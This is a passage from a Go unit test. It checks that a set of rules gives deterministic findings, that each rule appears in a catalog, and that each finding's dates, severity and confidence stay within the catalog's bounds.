		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(narrow)) {
			t.Errorf("rule %s Inputs() mismatch: full=%d narrow=%d", r.ID(), len(full), len(narrow))
		}
		revGot := r.Evaluate(reversed)
		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(revGot)) {
			t.Errorf("rule %s not deterministic on reversed input", r.ID())
		}

		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("rule %s missing from catalog", r.ID())
		}
		for _, f := range full {
			if strings.Contains(f.Title+" "+f.Description, "0001") {
				t.Errorf("rule %s emitted year 0001 on undated input: %s | %s", r.ID(), f.Title, f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s FirstSeen year=%d", r.ID(), f.FirstSeen.Year())
			}
			if rank[f.Severity] < rank[doc.BaseSeverity] || rank[f.Severity] > rank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
